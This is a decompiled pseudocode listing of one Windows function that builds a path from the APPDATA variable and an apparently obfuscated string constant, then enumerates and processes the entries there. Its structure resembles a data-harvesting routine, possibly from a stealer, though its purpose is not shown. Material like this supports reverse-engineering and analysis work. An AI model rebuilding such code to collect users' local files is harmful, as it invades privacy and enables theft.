int __cdecl sub_1025CA20(int a1)
{
  int *v1; // eax
  char *v2; // edi
  WCHAR *v3; // esi
  WCHAR *v4; // ecx
  __int16 v5; // ax
  unsigned __int16 *v6; // eax
  unsigned __int16 *v7; // edi
  WCHAR *v8; // ecx
  __int16 v9; // ax
  int v11; // edx
  WCHAR v12; // ax
  WCHAR *v13; // ecx
  __int16 v14; // ax
  unsigned __int16 *v15; // ecx
  __int16 v16; // ax
  int *v17; // eax
  _DWORD *v18; // eax
  unsigned int i; // ebx
  int v20; // eax
  const unsigned __int16 *v21; // edx
  __int16 *v22; // ecx
  __int16 v23; // ax
  const char *v24; // eax
  char *v25; // edi
  int *v26; // eax
  int *v27; // esi
  int *v28; // [esp+4h] [ebp-10h] BYREF
  size_t RequiredCount; // [esp+8h] [ebp-Ch] BYREF
  _DWORD *v30; // [esp+Ch] [ebp-8h]
  void *Block; // [esp+10h] [ebp-4h]

  v1 = sub_10235840();
  v28 = v1;
  if ( v1 == nullptr )
    return 0;
  if ( v1[3] == 0 )
    return 0;
  getenv_s(&RequiredCount, nullptr, 0, "APPDATA");
  if ( RequiredCount == 0 )
    return 0;
  v2 = (char *)malloc(RequiredCount);
  if ( v2 != nullptr )
  {
    getenv_s(&RequiredCount, v2, RequiredCount, "APPDATA");
    v3 = sub_1023A870(v2);
    memset(v2, 0, strlen(v2));
    free(v2);
    if ( v3 == nullptr )
      return 0;
    v4 = v3;
    do
      v5 = *v4++;
    while ( v5 != 0 );
    v6 = (unsigned __int16 *)malloc(2 * (v4 - (v3 + 1)) + 54);
    v7 = v6;
    v8 = v3;
    if ( v6 == nullptr )
    {
      do
        v9 = *v8++;
      while ( v9 != 0 );
      memset(v3, 0, 2 * (v8 - (v3 + 1)));
      free(v3);
      return 0;
    }
    v11 = (char *)v6 - (char *)v3;
    do
    {
      v12 = *v8++;
      *(WCHAR *)((char *)v8 + v11 - 2) = v12;
    }
    while ( v12 != 0 );
    sub_1023B370((int)v7, aQdtwWahgkIhotu);
    v13 = v3;
    do
      v14 = *v13++;
    while ( v14 != 0 );
    memset(v3, 0, 2 * (v13 - (v3 + 1)));
    free(v3);
    sub_10255F30(v7, word_102DCF04, (void **)&v28, 16);
    v15 = v7;
    do
      v16 = *v15++;
    while ( v16 != 0 );
    memset(v7, 0, 2 * (v15 - (v7 + 1)));
    free(v7);
    v17 = v28;
    Block = v28;
    if ( v28 == nullptr )
      return 0;
    if ( v28[3] != 0 )
    {
      v18 = sub_10235840();
      v30 = v18;
      if ( v18 != nullptr && v18[3] != 0 )
      {
        v17 = (int *)Block;
        for ( i = 0; i < *((_DWORD *)Block + 1); ++i )
        {
          v20 = *v17;
          v21 = *(const unsigned __int16 **)(v20 + 4 * i);
          if ( v21 != nullptr )
          {
            v22 = *(__int16 **)(v20 + 4 * i);
            do
              v23 = *v22++;
            while ( v23 != 0 );
            if ( ((char *)v22 - (char *)(v21 + 1)) >> 1 != 0 )
            {
              v24 = sub_10239060(v21, wcslen(v21) + 1);
              v25 = (char *)v24;
              if ( v24 != nullptr )
              {
                v26 = (int *)sub_1025C5A0(v24, a1);
                v27 = v26;
                if ( v26 != nullptr )
                {
                  sub_102355E0(
                    (int)v30,
                    v26,
                    (int (__cdecl *)(_DWORD))sub_1025AEA0,
                    (int (__cdecl *)(_DWORD, int))sub_1025ACC0);
                  sub_1023D540(v27);
                }
                memset(v25, 0, strlen(v25));
                free(v25);
              }
            }
          }
          v17 = (int *)Block;
        }
        goto LABEL_35;
      }
      v17 = (int *)Block;
    }
    v30 = nullptr;
LABEL_35:
    sub_10235710((int)v17, 1);
    free(Block);
    return (int)v30;
  }
  return 0;
}
